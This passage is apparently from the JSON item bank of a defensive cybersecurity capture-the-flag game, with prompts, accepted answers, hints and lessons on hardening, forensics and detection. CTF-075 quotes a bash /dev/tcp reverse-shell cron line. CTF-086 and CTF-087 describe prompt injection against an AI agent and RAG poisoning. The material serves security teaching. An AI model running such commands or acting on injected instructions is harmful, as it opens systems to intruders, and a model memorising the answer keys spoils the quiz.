      "prompt": "What 4-letter security model replaces implicit LAN trust with \"never trust, always verify\" per-request identity and device checks? (Two words: Zero _____ — submit both words or ZTNA).",
      "answers": [
        "zero trust",
        "ztna",
        "zero-trust"
      ],
      "hint": "Zero _____ architecture.",
      "toolHint": "status",
      "lesson": "Zero Trust assumes the network perimeter can be breached and authenticates every workload and session explicitly."
    },
    {
      "num": 46,
      "id": "CTF-046",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Linux & Kernel",
      "title": "Linux Kernel MAC Framework",
      "prompt": "Debian and Ubuntu enforce per-binary confinement profiles (stored in /etc/apparmor.d/) that stop compromised services from reading arbitrary files. Name this framework.",
      "answers": [
        "apparmor",
        "selinux"
      ],
      "hint": "Starts with App... (preinstalled on Debian/Ubuntu/CyberDeckOS).",
      "toolHint": "status",
      "lesson": "Running aa-enforce /etc/apparmor.d/* confines browsers, web servers, and parsers even if a zero-day occurs."
    },
    {
      "num": 47,
      "id": "CTF-047",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Linux & Kernel",
      "title": "Inspect Open Listening Sockets",
      "prompt": "On modern Linux systems (replacing legacy netstat), which 2-letter iproute2 command lists listening TCP/UDP sockets with owning process IDs (e.g., \"<cmd> -tulnp\")?",
      "answers": [
        "ss",
        "ss -tulnp"
      ],
      "hint": "Two identical letters standing for Socket Statistics.",
      "toolHint": "status",
      "lesson": "Regularly running \"ss -tulnp\" immediately exposes unauthorized reverse listeners or rogue local services."
    },
    {
      "num": 48,
      "id": "CTF-048",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "SOC & Crypto",
      "title": "Single-Byte XOR Keystream (0x2A)",
      "prompt": "Memory dump yielded XOR-obfuscated string (key 0x2A): \"69 73 68 6f 78 6e 6f 69 61\". Decrypt with built-in \"xor\".",
      "answers": [
        "cyberdeck"
      ],
      "hint": "Run: xor 0x2A <hex bytes>",
      "toolHint": "xor",
      "lesson": "Single-byte XOR is heavily used in malware config blocks; frequency analysis or known-plaintext cribbing cracks it in milliseconds."
    },
    {
      "num": 49,
      "id": "CTF-049",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "SOC & Crypto",
      "title": "Reversed Caesar +7 Recovery",
      "prompt": "Triage log contains reversed Caesar +7 payload: \"KYHBNAVVY\". Reverse first, then shift -7.",
      "answers": [
        "rootguard"
      ],
      "hint": "Chain: rev <text> -> caesar -7 <result>",
      "toolHint": "rev",
      "lesson": "Chaining simple transformations is common in CTF and malware droppers — break them down one reversible layer at a time."
    },
    {
      "num": 50,
      "id": "CTF-050",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "DFIR & Logs",
      "title": "SHA-256 Chain of Custody Check",
      "prompt": "Run built-in \"hash cyberdeck\" and submit the first 8 lowercase hexadecimal characters of the resulting SHA-256 digest.",
      "answers": [
        "e797a996",
        "e797a9960ae66084cc122a2cf48950f966ffbbdd3f03dc2b1b74e986c3c9a185"
      ],
      "hint": "Run: hash cyberdeck and copy the first 8 hex characters.",
      "toolHint": "hash",
      "lesson": "Cryptographic SHA-256 hashes (starting with e797a996 for \"cyberdeck\") prove digital evidence was not altered during DFIR chain-of-custody."
    },
    {
      "num": 51,
      "id": "CTF-051",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Web & OWASP",
      "title": "Subresource Integrity Attribute",
      "prompt": "When loading a third-party stylesheet or script from a CDN, which 3-letter security mechanism (HTML attribute \"integrity=\") verifies the file hash before execution?",
      "answers": [
        "sri",
        "subresource integrity",
        "integrity"
      ],
      "hint": "Short for Subresource Integrity.",
      "toolHint": "status",
      "lesson": "SRI guarantees a compromised CDN cannot silently swap a trusted library for malicious JavaScript."
    },
    {
      "num": 52,
      "id": "CTF-052",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Network Forensics",
      "title": "Encrypted DNS Over TLS Port",
      "prompt": "While DNS-over-HTTPS (DoH) uses TCP/443, what dedicated TCP port is assigned by IANA for DNS-over-TLS (DoT)?",
      "answers": [
        "853",
        "tcp/853",
        "port 853"
      ],
      "hint": "Three-digit port in the 850s.",
      "toolHint": "status",
      "lesson": "Configuring systemd-resolved with DNSOverTLS=yes encrypts resolver lookups over TCP/853."
    },
    {
      "num": 53,
      "id": "CTF-053",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Linux & Kernel",
      "title": "Systemd Journal Forensic Reader",
      "prompt": "Which single Linux command queries structured systemd service, kernel, and authentication logs (e.g., \"<cmd> -u ssh -n 50\")?",
      "answers": [
        "journalctl"
      ],
      "hint": "Ends in ctl, reads the systemd journal.",
      "toolHint": "status",
      "lesson": "journalctl -p err -b surfaces high-priority boot errors and intrusion anomalies across all systemd units."
    },
    {
      "num": 54,
      "id": "CTF-054",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "Cloud & IAM",
      "title": "TLS Certificate Transparency",
      "prompt": "Which 4-letter protocol upgrades HTTP/2 & TLS handshakes to 1-RTT while removing weak CBC/RC4/SHA-1 ciphers permanently? (Format: TLS 1.X)",
      "answers": [
        "tls 1.3",
        "tls1.3",
        "1.3"
      ],
      "hint": "Latest major version of Transport Layer Security.",
      "toolHint": "status",
      "lesson": "Enforcing TLS 1.3 + Forward Secrecy (ECDHE) protects recorded traffic against future private-key compromise."
    },
    {
      "num": 55,
      "id": "CTF-055",
      "tier": "normal",
      "tierLabel": "NORMAL",
      "xp": 200,
      "reqRank": 2,
      "domain": "DFIR & Logs",
      "title": "DNS Tunneling Detection Signal",
      "prompt": "Inspect \"cat dns_zone.txt\". What high-entropy subdomain pattern is used to exfiltrate stolen bytes covertly over DNS TXT/A queries? (Two words: DNS _____)",
      "answers": [
        "dns tunneling",
        "dns exfiltration",
        "tunneling"
      ],
      "hint": "Check \"cat dns_zone.txt\" — covert channel over DNS.",
      "toolHint": "cat",
      "lesson": "Monitoring abnormal DNS query length, Shannon entropy, and NXDOMAIN bursts catches DNS C2 tunnels quickly."
    },
    {
      "num": 56,
      "id": "CTF-056",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "domain": "Linux & Kernel",
      "title": "Shadow Persistence SUID Audit",
      "prompt": "Inspect \"cat crontab.bak\". Identify the 4-digit octal mode matching \"-rwsr-xr-x\" (verify via \"chmod 4755\") that allows a binary to run with owner root privileges.",
      "answers": [
        "4755"
      ],
      "hint": "SUID adds 4000 to standard 755 -> test with \"chmod 4755\".",
      "toolHint": "chmod",
      "lesson": "Audit unexpected SUID binaries regularly using \"find / -perm -4000 -type f 2>/dev/null\"."
    },
    {
      "num": 57,
      "id": "CTF-057",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "domain": "Linux & Kernel",
      "title": "Sticky Bit Shared Directory Mode",
      "prompt": "Why can non-root users create files in /tmp without deleting other users' files? Give the 4-digit octal mode for \"drwxrwxrwt\" (rwx for all + Sticky Bit).",
      "answers": [
        "1777"
      ],
      "hint": "Sticky bit = 1000 + 777 -> test with \"chmod 1777\".",
      "toolHint": "chmod",
      "lesson": "Always verify /tmp and /var/tmp retain the 1777 sticky bit and mount with noexec,nosuid,nodev where possible."
    },
    {
      "num": 58,
      "id": "CTF-058",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "domain": "DFIR & Logs",
      "title": "Disguised ELF Binary Magic Bytes",
      "prompt": "File Carving -> An image named \"invoice.jpg\" actually starts with hex magic bytes \"7F 45 4C 46\". Name this 3-letter executable binary format.",
      "answers": [
        "elf",
        "linux elf"
      ],
      "hint": "45 4C 46 in ASCII spells the 3-letter Linux binary format.",
      "toolHint": "hex2txt",
      "lesson": "Never trust file extensions! Always inspect magic bytes (\"file\" or \"xxd\") during malware upload validation."
    },
    {
      "num": 59,
      "id": "CTF-059",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "domain": "DFIR & Logs",
      "title": "Disguised Windows PE Magic Bytes",
      "prompt": "Forensics -> An uploaded archive begins with hex \"4D 5A\" (\"MZ\") followed by a PE header. What 2-letter format identifies Windows executables/DLLs?",
      "answers": [
        "pe",
        "mz",
        "pe32",
        "pe64"
      ],
      "hint": "Portable Executable (2 letters).",
      "toolHint": "hex2txt",
      "lesson": "Blocking unexpected MZ/PE and ELF magic bytes at upload gateways prevents polyglot payload staging."
    },
    {
      "num": 60,
      "id": "CTF-060",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "domain": "DFIR & Logs",
      "title": "ZIP / DOCX / JAR Archive Magic",
      "prompt": "Carving -> A raw packet capture contains embedded bytes starting with \"50 4B 03 04\" (\"PK..\"). Name the 3-letter archive format.",
      "answers": [
        "zip",
        "pkzip"
      ],
      "hint": "Named after Phil Katz (PK) — 3-letter archive format.",
      "toolHint": "hex2txt",
      "lesson": "DOCX, XLSX, APK, and JAR files all use ZIP magic headers; inspect inner manifests before opening untrusted files."
    },
    {
      "num": 61,
      "id": "CTF-061",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "domain": "Malware & MITRE",
      "title": "MITRE ATT&CK Ransomware Encryption",
      "prompt": "Threat Intel -> A ransomware syndicate encrypts production Linux volumes for extortion. What MITRE ATT&CK Technique ID covers \"Data Encrypted for Impact\" (Txxxx)?",
      "answers": [
        "t1486"
      ],
      "hint": "Impact tactic ID starting with T148..",
      "toolHint": "status",
      "lesson": "Mapping incidents to MITRE ATT&CK IDs (like T1486) lets SOC teams build reusable Sigma/EDR detection rules."
    },
    {
      "num": 62,
      "id": "CTF-062",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "domain": "Malware & MITRE",
      "title": "MITRE ATT&CK Phishing Initial Access",
      "prompt": "Incident Report -> Employee clicked a spoofed invoice attachment leading to workstation compromise. What MITRE ATT&CK Technique ID covers Phishing (Txxxx)?",
      "answers": [
        "t1566"
      ],
      "hint": "Initial Access technique ID in the T156x range.",
      "toolHint": "status",
      "lesson": "T1566 (Phishing) remains a top initial access vector — combine DMARC p=reject with FIDO2 hardware MFA."
    },
    {
      "num": 63,
      "id": "CTF-063",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "domain": "Malware & MITRE",
      "title": "MITRE ATT&CK OS Credential Dumping",
      "prompt": "EDR Alert -> Suspicious process attempted to read LSASS memory / /etc/shadow hashes. What MITRE ATT&CK Technique ID covers OS Credential Dumping (Txxxx)?",
      "answers": [
        "t1003"
      ],
      "hint": "Credential Access ID starting with T100..",
      "toolHint": "status",
      "lesson": "Enable Credential Guard (Windows) and strict ptrace_scope=2 + shadow permissions (Linux) to block T1003."
    },
    {
      "num": 64,
      "id": "CTF-064",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "domain": "Malware & MITRE",
      "title": "MITRE ATT&CK Process Injection",
      "prompt": "Memory Forensics -> Malware allocated RWX memory inside a trusted svchost.exe process. What MITRE ATT&CK Technique ID covers Process Injection (Txxxx)?",
      "answers": [
        "t1055"
      ],
      "hint": "Defense Evasion / Privilege Escalation ID T105x.",
      "toolHint": "status",
      "lesson": "Monitor unbacked executable memory regions (Volatility malfind) and anomalous cross-process OpenProcess calls."
    },
    {
      "num": 65,
      "id": "CTF-065",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "domain": "Malware & MITRE",
      "title": "MITRE ATT&CK Command & Scripting",
      "prompt": "SOC Alert -> Encoded PowerShell / Bash one-liner spawned directly from a web server worker. What MITRE ATT&CK Technique ID covers Command and Scripting Interpreter (Txxxx)?",
      "answers": [
        "t1059"
      ],
      "hint": "Execution tactic ID in the T105x range.",
      "toolHint": "status",
      "lesson": "Web workers (www-data/nginx) should almost never spawn interactive shells; alert immediately on T1059 child processes."
    },
    {
      "num": 66,
      "id": "CTF-066",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "domain": "Linux & Kernel",
      "title": "Firewall Rule Shadowing Audit",
      "prompt": "Inspect \"cat firewall.rules\". Rule #1 ALLOWS 0.0.0.0/0 to TCP/22 BEFORE Rule #2 DENIES 203.0.113.0/24. Because iptables evaluates top-down, which rule number shadows the deny?",
      "answers": [
        "1",
        "rule 1",
        "rule #1"
      ],
      "hint": "Check \"cat firewall.rules\" — first matching rule wins in iptables.",
      "toolHint": "cat",
      "lesson": "Always place specific DENY/DROP rules above broad ALLOW rules, or better yet use a default-DROP policy with narrow allowlists."
    },
    {
      "num": 67,
      "id": "CTF-067",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "domain": "Linux & Kernel",
      "title": "Kernel Ptrace Restriction Sysctl",
      "prompt": "Which Linux sysctl parameter (kernel.yama._____) restricts non-root processes from attaching debuggers or dumping memory of sibling user processes?",
      "answers": [
        "ptrace_scope",
        "kernel.yama.ptrace_scope"
      ],
      "hint": "Starts with ptrace_... under kernel.yama.",
      "toolHint": "status",
      "lesson": "Setting kernel.yama.ptrace_scope = 2 prevents user-space malware from injecting into your running browser or SSH agent."
    },
    {
      "num": 68,
      "id": "CTF-068",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "domain": "Linux & Kernel",
      "title": "Kernel Pointer Leak Protection",
      "prompt": "To harden Debian against local kernel exploits, which sysctl key (kernel._____) hides raw kernel memory addresses in /proc/kallsyms from unprivileged users?",
      "answers": [
        "kptr_restrict",
        "kernel.kptr_restrict"
      ],
      "hint": "Short for Kernel Pointer Restrict (kptr_...).",
      "toolHint": "status",
      "lesson": "Setting kernel.kptr_restrict = 2 deprives local privilege-escalation exploits of KASLR memory layout info."
    },
    {
      "num": 69,
      "id": "CTF-069",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "domain": "Linux & Kernel",
      "title": "Linux Kernel Audit Subsystem",
      "prompt": "Which Linux kernel auditing daemon logs every syscall, file modification on /etc/passwd, and execve command for forensic incident timelines?",
      "answers": [
        "auditd",
        "linux audit"
      ],
      "hint": "Ends with \"d\" for daemon — pairs with ausearch & aureport.",
      "toolHint": "status",
      "lesson": "Configuring immutable auditd rules on /etc/sudoers, /etc/ssh/sshd_config, and /etc/cron* captures tamper attempts instantly."
    },
    {
      "num": 70,
      "id": "CTF-070",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "domain": "SOC & Crypto",
      "title": "JWT + XOR Chained Recovery",
      "prompt": "Inspect \"cat auth_jwt.tok\" (unlocks at Rank 2+). Decode the JWT with \"jwtdec\", extract the hex \"cipher\" claim, and decrypt it with \"xor 0x3F <hex>\".",
      "answers": [
        "mirage_key",
        "fs{mirage_key}"
      ],
      "hint": "Chain: cat auth_jwt.tok -> jwtdec <tok> -> xor 0x3F <cipher>",
      "toolHint": "jwtdec",
      "lesson": "Chained JWT + XOR extraction mirrors real-world token & malware configuration reverse engineering."
    },
    {
      "num": 71,
      "id": "CTF-071",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "domain": "SOC & Crypto",
      "title": "XOR Keystream Recovery (0x55)",
      "prompt": "Forensic memory slice (XOR key 0x55): \"1e 10 07 1b 10 19 0a 06 1d 1c 10 19 11\". Decrypt using built-in \"xor\".",
      "answers": [
        "kernel_shield"
      ],
      "hint": "Run: xor 0x55 <hex bytes>",
      "toolHint": "xor",
      "lesson": "Byte 0x55 (01010101 in binary) is a classic alternating-bit obfuscation mask found in firmware and packers."
    },
    {
      "num": 72,
      "id": "CTF-072",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "domain": "AppSec & Containers",
      "title": "Dangerous Docker Socket Mount",
      "prompt": "Container Audit -> A developer mounted \"/var/run/_____\" inside an untrusted web container, granting instant host root escape. Name the exact socket filename.",
      "answers": [
        "docker.sock",
        "/var/run/docker.sock"
      ],
      "hint": "Ends in .sock inside /var/run/.",
      "toolHint": "status",
      "lesson": "Never mount /var/run/docker.sock into internet-facing containers; anyone inside can spawn a privileged host container."
    },
    {
      "num": 73,
      "id": "CTF-073",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "domain": "AppSec & Containers",
      "title": "Linux Container Syscall Filter",
      "prompt": "Which Linux kernel sandboxing mechanism filters allowed system calls per container process using BPF policies (often paired with AppArmor)?",
      "answers": [
        "seccomp",
        "seccomp-bpf"
      ],
      "hint": "Short for Secure Computing Mode.",
      "toolHint": "status",
      "lesson": "Seccomp blocks risky kernel syscalls (like kexec_load, ptrace, mount) inside containers and web browsers."
    },
    {
      "num": 74,
      "id": "CTF-074",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "domain": "Network Forensics",
      "title": "CIDR /22 Supernet Host Capacity",
      "prompt": "Enterprise SOC allocates 10.44.0.0/22 for a corporate office. Use \"cidr 10.44.0.0/22\" to find the exact broadcast IP of this supernet.",
      "answers": [
        "10.44.3.255"
      ],
      "hint": "Run: cidr 10.44.0.0/22",
      "toolHint": "cidr",
      "lesson": "A /22 aggregates four contiguous /24 blocks (.0.0 through .3.255 = 1,022 usable hosts)."
    },
    {
      "num": 75,
      "id": "CTF-075",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "domain": "DFIR & Logs",
      "title": "Suspicious Cron Reverse Listener",
      "prompt": "Incident Triage -> Root crontab contains: \"*/5 * * * * /bin/bash -c 'exec 5<>/dev/tcp/198.51.100.7/4444'\". Which standard Linux virtual path is abused here to open a raw socket?",
      "answers": [
        "/dev/tcp",
        "dev/tcp"
      ],
      "hint": "Bash built-in pseudo-device path starting with /dev/...",
      "toolHint": "status",
      "lesson": "Bash /dev/tcp requires zero external tools like netcat — restrict egress firewall ports so outbound 4444 drops immediately."
    },
    {
      "num": 76,
      "id": "CTF-076",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "domain": "Web & OWASP",
      "title": "JavaScript Prototype Pollution Key",
      "prompt": "Node.js Code Review -> Unsanitized JSON recursive merge allows an attacker to inject properties into every JS object via what special 9-character key?",
      "answers": [
        "__proto__",
        "constructor.prototype"
      ],
      "hint": "Double underscore + proto + double underscore.",
      "toolHint": "status",
      "lesson": "Guard object merges with Object.create(null) or explicitly reject __proto__, constructor, and prototype keys."
    },
    {
      "num": 77,
      "id": "CTF-077",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "domain": "Web & OWASP",
      "title": "JWT Asymmetric-to-HMAC Confusion",
      "prompt": "Critical Auth Bug -> Server expected RS256 (public/private key) but let an attacker sign an HS256 token using the server's public key. Name this 2-word vulnerability: Algorithm _____.",
      "answers": [
        "algorithm confusion",
        "confusion",
        "key confusion"
      ],
      "hint": "Algorithm C________.",
      "toolHint": "status",
      "lesson": "Always enforce a single fixed verification algorithm matching your key type; never trust the token header alg blindly."
    },
    {
      "num": 78,
      "id": "CTF-078",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "domain": "Cloud & IAM",
      "title": "AWS IMDSv2 Defense Mechanism",
      "prompt": "Why does enforcing AWS IMDSv2 neutralize simple GET-based SSRF metadata theft? Because IMDSv2 requires a session token fetched via which HTTP verb (3 letters)?",
      "answers": [
        "put",
        "http put"
      ],
      "hint": "3-letter HTTP method required before GETting metadata in IMDSv2.",
      "toolHint": "status",
      "lesson": "Enforcing HttpTokens=required (IMDSv2) stops classic GET SSRF proxies from reading IAM instance role credentials."
    },
    {
      "num": 79,
      "id": "CTF-079",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "domain": "DFIR & Logs",
      "title": "DNS Exfil Hex Label Decode",
      "prompt": "DNS resolver captured anomalous query: \"455846494c.01.sync-check.invalid\". Decode the hex leftmost label.",
      "answers": [
        "exfil"
      ],
      "hint": "Run: hex2txt <first label>",
      "toolHint": "hex2txt",
      "lesson": "Hex-encoded leftmost DNS labels are a textbook signature of covert data exfiltration tools like dnscat2."
    },
    {
      "num": 80,
      "id": "CTF-080",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "domain": "Linux & Kernel",
      "title": "Linux Kernel Fine-Grained Privilege",
      "prompt": "Instead of granting full root SUID to /usr/bin/ping, modern Linux grants only \"cap_net_raw\" using what 12-letter privilege model (plural: Linux _____)?",
      "answers": [
        "capabilities",
        "linux capabilities",
        "posix capabilities"
      ],
      "hint": "Managed with getcap and setcap.",
      "toolHint": "status",
      "lesson": "Audit binary capabilities via \"getcap -r / 2>/dev/null\" — overly broad caps like cap_setuid enable instant root escalation."
    },
    {
      "num": 81,
      "id": "CTF-081",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "domain": "SOC & Crypto",
      "title": "Apex Shard Triple-Cipher Unwrap",
      "prompt": "Inspect \"cat apex_shard.enc\" (TElWQUNWS1o=). Chain 3 built-in tools: b64dec -> rev -> atbash to recover the Apex Master Flag.",
      "answers": [
        "apexzero",
        "fs{apexzero}"
      ],
      "hint": "Chain: b64dec TElWQUNWS1o= -> rev <out> -> atbash <out>",
      "toolHint": "b64dec",
      "lesson": "Layered transformations test disciplined step-by-step analysis — verify every intermediate output cleanly."
    },
    {
      "num": 82,
      "id": "CTF-082",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "domain": "SOC & Crypto",
      "title": "Triple-Layer Hex + XOR + Caesar",
      "prompt": "Elite Artifact -> Payload was shifted Caesar +3, XORed with 0x42, and output as hex: \"11 09 06 13 15 10 12 1d 10 11 14\". Recover the original phrase.",
      "answers": [
        "phantom_ops"
      ],
      "hint": "Reverse order: xor 0x42 <hex> -> caesar -3 <text>",
      "toolHint": "xor",
      "lesson": "Always invert multi-layer crypto pipelines in exact LIFO (Last-In, First-Out) reverse order!"
    },
    {
      "num": 83,
      "id": "CTF-083",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "domain": "SOC & Crypto",
      "title": "Triple-Layer Base64 + Atbash + Rev",
      "prompt": "Intercepted Vault Key -> \"Q1ZLWl9HWlNWR1JTRA==\". Unwrap Base64, reverse it, and apply Atbash.",
      "answers": [
        "whitehat_apex"
      ],
      "hint": "Chain: b64dec -> rev -> atbash",
      "toolHint": "b64dec",
      "lesson": "Combining encoding + transposition + substitution mirrors real CTF final bosses and custom packer stages."
    },
    {
      "num": 84,
      "id": "CTF-084",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "domain": "AI Security & PQC",
      "title": "NIST Post-Quantum KEM Standard",
      "prompt": "To protect encrypted traffic against \"Harvest Now, Decrypt Later\" quantum threats, NIST standardized Kyber in FIPS 203 under what hyphenated name (ML-___)?",
      "answers": [
        "ml-kem",
        "kyber",
        "ml-kem-768",
        "fips 203"
      ],
      "hint": "Module-Lattice Key Encapsulation Mechanism (ML-___).",
      "toolHint": "status",
      "lesson": "Hybrid X25519MLKEM768 is already live in Chrome, Cloudflare, and OpenSSH — adopt PQC early for long-lived secrets."
    },
    {
      "num": 85,
      "id": "CTF-085",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "domain": "AI Security & PQC",
      "title": "NIST Post-Quantum Signature Standard",
      "prompt": "Under FIPS 204, NIST standardized the Dilithium post-quantum digital signature algorithm under what hyphenated name (ML-___)?",
      "answers": [
        "ml-dsa",
        "dilithium",
        "fips 204"
      ],
      "hint": "Module-Lattice Digital Signature Algorithm (ML-___).",
      "toolHint": "status",
      "lesson": "ML-DSA replaces vulnerable RSA/ECDSA code-signing and TLS certificate signatures against future quantum computers."
    },
    {
      "num": 86,
      "id": "CTF-086",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "domain": "AI Security & PQC",
      "title": "Indirect LLM Prompt Injection Defense",
      "prompt": "An AI support agent summarizes untrusted web pages containing hidden instructions telling it to call delete_user(). Name this 2-word AI attack (OWASP LLM01).",
      "answers": [
        "prompt injection",
        "indirect prompt injection"
      ],
      "hint": "OWASP Top 10 for LLM #1: ______ Injection.",
      "toolHint": "status",
      "lesson": "Never grant an LLM autonomous privileged tool calls over untrusted data without strict schema bounds and human approval."
    },
    {
      "num": 87,
      "id": "CTF-087",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "domain": "AI Security & PQC",
      "title": "RAG Vector Knowledge Poisoning",
      "prompt": "Attackers plant manipulated documents into an enterprise vector database so an AI assistant outputs malicious code snippets. What 3-letter AI retrieval architecture is being poisoned?",
      "answers": [
        "rag",
        "retrieval-augmented generation"
      ],
      "hint": "Retrieval-Augmented Generation (3 letters).",
      "toolHint": "status",
      "lesson": "Apply document provenance signing, access-control filtering, and strict output sanitization across RAG pipelines."
    },
    {
      "num": 88,
      "id": "CTF-088",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "domain": "Windows & AD",
      "title": "Active Directory Kerberoasting Event",
      "prompt": "Threat Hunting -> An unprivileged domain account requests dozens of RC4-encrypted Service Tickets (TGS) in 5 seconds for offline cracking. Which Windows Security Event ID logs TGS requests?",
      "answers": [
        "4769",
        "event 4769",
        "event id 4769"
      ],
      "hint": "Four-digit Windows Security Event ID in the 476x range.",
      "toolHint": "status",
      "lesson": "Alerting on Event ID 4769 with Ticket Encryption Type 0x17 (RC4) rapidly detects Kerberoasting in Active Directory."
    },
    {
      "num": 89,
      "id": "CTF-089",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "domain": "Windows & AD",
      "title": "Windows Successful Logon Event ID",
      "prompt": "DFIR Timeline -> You are correlating lateral movement Logon Type 3 (Network) and Type 10 (RDP) entries in Security.evtx. What 4-digit Event ID marks a successful logon?",
      "answers": [
        "4624",
        "event 4624",
        "event id 4624"
      ],
      "hint": "Paired with 4625 (Failed Logon).",
      "toolHint": "status",
      "lesson": "Correlating Event 4624 Logon Types (2=Interactive, 3=Network, 10=RDP) exposes lateral movement timelines cleanly."
    },
    {
      "num": 90,
      "id": "CTF-090",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "domain": "Windows & AD",
      "title": "Golden Ticket Forgery Account",
      "prompt": "If an adversary compromises the password hash of which 6-letter built-in Active Directory account can they forge Kerberos TGT Golden Tickets for the entire domain?",
      "answers": [
        "krbtgt"
      ],
      "hint": "Built-in Kerberos Ticket Granting Ticket account (6 letters).",
      "toolHint": "status",
      "lesson": "Recovering from domain compromise requires resetting the krbtgt password TWICE (separated by ticket lifetime)."
    },
    {
      "num": 91,
      "id": "CTF-091",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "domain": "Network Forensics",
      "title": "Internet Route Hijack Defense",
      "prompt": "To prevent malicious ASN route leaks and BGP prefix hijacking at global internet exchanges, network operators sign ROAs using what 4-letter cryptographic framework?",
      "answers": [
        "rpki",
        "route origin validation",
        "rov"
      ],
      "hint": "Resource Public Key Infrastructure (4 letters).",
      "toolHint": "status",
      "lesson": "Deploying RPKI Route Origin Authorizations (ROAs) + ROV drops unauthorized BGP prefix announcements automatically."
    },
    {
      "num": 92,
      "id": "CTF-092",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "domain": "AppSec & Containers",
      "title": "Software Bill of Materials Standard",
      "prompt": "After Log4Shell and XZ Utils supply-chain attacks, governments require a machine-readable inventory of every nested library inside a build. Name this 4-letter acronym.",
      "answers": [
        "sbom",
        "software bill of materials"
      ],
      "hint": "Short for Software Bill of Materials.",
      "toolHint": "status",
      "lesson": "Generating CycloneDX or SPDX SBOMs in CI lets security teams locate vulnerable transitive dependencies in seconds."
    },
    {
      "num": 93,
      "id": "CTF-093",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "domain": "AppSec & Containers",
      "title": "Kubernetes Cluster Secret Store",
      "prompt": "Cloud Audit -> Misconfigured firewall exposed TCP/2379 on a Kubernetes control plane without mTLS, allowing unauthenticated reads of all cluster Secrets. Name this 4-letter datastore.",
      "answers": [
        "etcd"
      ],
      "hint": "Distributed key-value store backing Kubernetes (4 letters).",
      "toolHint": "status",
      "lesson": "Always bind etcd to private interfaces, require mutual TLS client certificates, and enable encryption at rest."
    },
    {
      "num": 94,
      "id": "CTF-094",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "domain": "AppSec & Containers",
      "title": "Supply Chain Dependency Confusion",
      "prompt": "An attacker registers a public npm/PyPI package with the exact same name as a company's internal private package at version 99.0.0 so CI installs it. Name this 2-word attack: Dependency _____.",
      "answers": [
        "dependency confusion",
        "confusion",
        "namespace confusion"
      ],
      "hint": "Dependency C________.",
      "toolHint": "status",
      "lesson": "Use scoped registries (@org/pkg), lockfiles with SHA-512 integrity hashes, and private registry pinning."
    },
    {
      "num": 95,
      "id": "CTF-095",
      "tier": "elite",
      "tierLabel": "ELITE",
